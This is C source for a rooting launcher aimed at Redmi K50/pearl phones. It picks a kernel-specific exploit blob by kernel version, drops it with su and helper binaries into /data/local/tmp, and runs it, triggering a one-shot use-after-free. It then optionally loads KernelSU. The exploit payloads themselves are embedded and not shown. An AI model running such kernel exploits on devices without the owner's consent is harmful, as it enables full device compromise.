// mi_pearl_root: one-file root (+ optional KernelSU) for Redmi pearl
// supports 5.10.101 (Redmi K50 rubens) / 136 / 168 / 198 / 209(A14+A15) / 226 / 236
//
// usage:
//   mi_pearl_root [--v 101|136|168|198|209|226|236] [ksu]
//   mi_pearl_root                # auto-detect by uname, plain root
//   mi_pearl_root --v 226 ksu    # root + KernelSU late-load
#define _GNU_SOURCE
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/system_properties.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

#define D "/data/local/tmp"

extern const unsigned char b101_start[], b101_end[];
extern const unsigned char b136_start[], b136_end[];
extern const unsigned char b168_start[], b168_end[];
extern const unsigned char b198_start[], b198_end[];
extern const unsigned char b209p_start[], b209p_end[];
extern const unsigned char b209k_start[], b209k_end[];
extern const unsigned char b226_start[], b226_end[];
extern const unsigned char b236_start[], b236_end[];
extern const unsigned char brsh_start[], brsh_end[];
extern const unsigned char bsu_start[], bsu_end[];
extern const unsigned char bns_start[], bns_end[];
extern const unsigned char bksud_start[], bksud_end[];
extern const unsigned char bapk_start[], bapk_end[];

#define BLOB(sym, lenp) do { *(lenp) = (unsigned)(sym##_end - sym##_start); } while (0)

static int is_k50pro(void)
{
    char dev[PROP_VALUE_MAX + 1];

    memset(dev, 0, sizeof(dev));
    __system_property_get("ro.product.device", dev);

    /* Redmi K50 Pro = matisse */
    return !strcasecmp(dev, "matisse");
}

static int write_file(const char *path, const unsigned char *data,
                      unsigned int len, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    unsigned int off = 0;

    if (fd < 0) return -1;
    while (off < len) {
        ssize_t n = write(fd, data + off, len - off);
        if (n <= 0) { close(fd); return -1; }
        off += (unsigned int)n;
    }
    fchmod(fd, mode);
    close(fd);
    return 0;
}

static int detect_target(void)
{
    struct utsname u;
    const char *p;
    if (uname(&u) != 0) return 0;
    p = strstr(u.release, "5.10.");
    if (!p) return 0;
    int v = atoi(p + 5);
    if (v == 101)
        return 101;
    if (v == 209)
        return is_k50pro() ? 2090 : 209;
    if (v == 136 || v == 168 || v == 198 || v == 226 || v == 236)
        return v;
    return 0;
}


static int su_works(void)
{
    return system(D "/su -c 'echo ok' >/dev/null 2>&1") == 0;
}

static void usage(void)
{
    puts("usage: mi_pearl_root [--v 101|136|168|198|209|209k|226|236] [ksu]");
    puts("  101 = kernel 5.10.101 (Redmi K50 rubens / MIUI13 Android 12)");
    puts("  209 = kernel 5.10.209 (automatic: matisse/K50 Pro -> K50 Pro blob, else pearl blob)");
    puts("  209k = force the Redmi K50 Pro (matisse) 209 exploit");
    puts("  ksu: also install/late-load KernelSU (needs the KSU app once, SuCompat on)");
}

int main(int argc, char **argv)
{
    const unsigned char *exe = NULL;
    unsigned int exe_len = 0, len = 0;
    int target = 0, want_ksu = 0, i, ok = 0;
    pid_t pid;

    for (i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--v") || !strcmp(a, "-v") ||
            !strcmp(a, "--target") || !strcmp(a, "-t")) {
            if (i + 1 >= argc) {
                puts("[!] unknown option; use --v 101|136|168|198|209|209k|226|236  (ksu)");
                continue;
            }
            {
                const char *val = argv[++i];
                if (!strcasecmp(val, "209k") || !strcasecmp(val, "k50") ||
                    !strcasecmp(val, "k50pro") || !strcasecmp(val, "matisse"))
                    target = 2090;
                else if (!strcasecmp(val, "rubens"))
                    target = 101;
                else
                    target = atoi(val);
            }
        } else if (!strcasecmp(a, "209k") || !strcasecmp(a, "k50") ||
                   !strcasecmp(a, "k50pro") || !strcasecmp(a, "matisse")) {
            target = 2090;
        } else if (!strcasecmp(a, "rubens")) {
            target = 101;
        } else if (!strcasecmp(a, "ksu") || !strcmp(a, "--ksu")) {
            want_ksu = 1;
        } else if (!strcmp(a, "-h") || !strcmp(a, "--help")) {
            usage();
            return 0;
        } else if (isdigit((unsigned char)a[0])) {
            target = atoi(a);
        } else {
            usage();
            return 2;
        }
    }


    if (!target) target = detect_target();
    if (target == 209 && is_k50pro())
        target = 2090;
    if (!target) {
        puts("[-] cannot detect kernel target, use --v 101|136|168|198|209|209k|226|236");
        return 4;
    }

    switch (target) {
    case 101: exe = b101_start; BLOB(b101, &exe_len); break;
    case 136: exe = b136_start; BLOB(b136, &exe_len); break;
    case 168: exe = b168_start; BLOB(b168, &exe_len); break;
    case 198: exe = b198_start; BLOB(b198, &exe_len); break;
    case 209: exe = b209p_start; BLOB(b209p, &exe_len); break;
    case 2090: exe = b209k_start; BLOB(b209k, &exe_len); break;
    case 226: exe = b226_start; BLOB(b226, &exe_len); break;
    case 236: exe = b236_start; BLOB(b236, &exe_len); break;
    default:
        printf("[-] unsupported target %d\n", target);
        return 4;
    }

    if (target == 2090)
        printf("[*] MTK root: target=209 (Redmi K50 Pro / matisse blob)%s\n",
               want_ksu ? " + KernelSU" : "");
    else
        printf("[*] MTK root: target=%d%s\n", target, want_ksu ? " + KernelSU" : "");

    if (write_file(D "/.pearl_target", exe, exe_len, 0755) != 0 ||
        write_file(D "/rsh", brsh_start, (unsigned)(brsh_end - brsh_start), 0755) != 0 ||
        write_file(D "/su", bsu_start, (unsigned)(bsu_end - bsu_start), 0755) != 0 ||
        write_file(D "/ns_install", bns_start, (unsigned)(bns_end - bns_start), 0755) != 0) {
        perror("write");
        return 5;
    }

    if (want_ksu) {
        BLOB(bksud, &len);
        if (write_file(D "/ksud", bksud_start, len, 0755) != 0) {
            perror("write ksud");
            return 5;
        }
        if (write_file(D "/.pearl_ksu.apk", bapk_start,
                       (unsigned)(bapk_end - bapk_start), 0644) != 0) {
            perror("write apk");
            return 5;
        }
        if (system("pm list packages 2>/dev/null | grep -q me.weishu.kernelsu") != 0) {
            puts("[*] installing KernelSU manager");
            system("pm install -r " D "/.pearl_ksu.apk 2>&1 | tail -1");
        }
    }

    puts("[*] starting exploit");
    fflush(stdout);
    pid = fork();
    if (pid == 0) {
        int fd;
        setsid();
        fd = open(D "/.pearl_root.log", O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (fd >= 0) { dup2(fd, 1); dup2(fd, 2); if (fd > 2) close(fd); }
        fd = open("/dev/null", O_RDONLY);
        if (fd >= 0) { dup2(fd, 0); close(fd); }
        execl(D "/.pearl_target", "mi_pearl_root", (char *)NULL);
        _exit(127);
    }
    if (pid < 0) { perror("fork"); return 5; }

    for (i = 0; i < 150; i++) {
        sleep(1);
        if (su_works()) { ok = 1; break; }
    }
    if (!ok) {
        puts("[-] exploit did not come up (UAF is one-shot; reboot and retry)");
        return 6;
    }

    puts("[+] root ready:");
    fflush(stdout);
    system(D "/su -c 'id; getenforce'");

    if (want_ksu) {
        puts("[*] KernelSU late-load");
        fflush(stdout);
        system(D "/su -c '" D "/ksud late-load'");
        system("grep kernelsu /proc/modules || echo '[-] kernelsu not in /proc/modules'");
        system("getenforce");
        puts("[+] KSU active for this boot.");
        puts("    On the phone: KernelSU -> Settings -> enable SuCompat,");
        puts("    then: adb shell /system/bin/su -c id  (allow shell once)");
        puts("[!] ghostlock su is disabled after late-load (SELinux enforcing).");
    } else {
        puts("[+] done: adb shell su -c \"cmd\" works (this boot only)");
    }
    return 0;
}
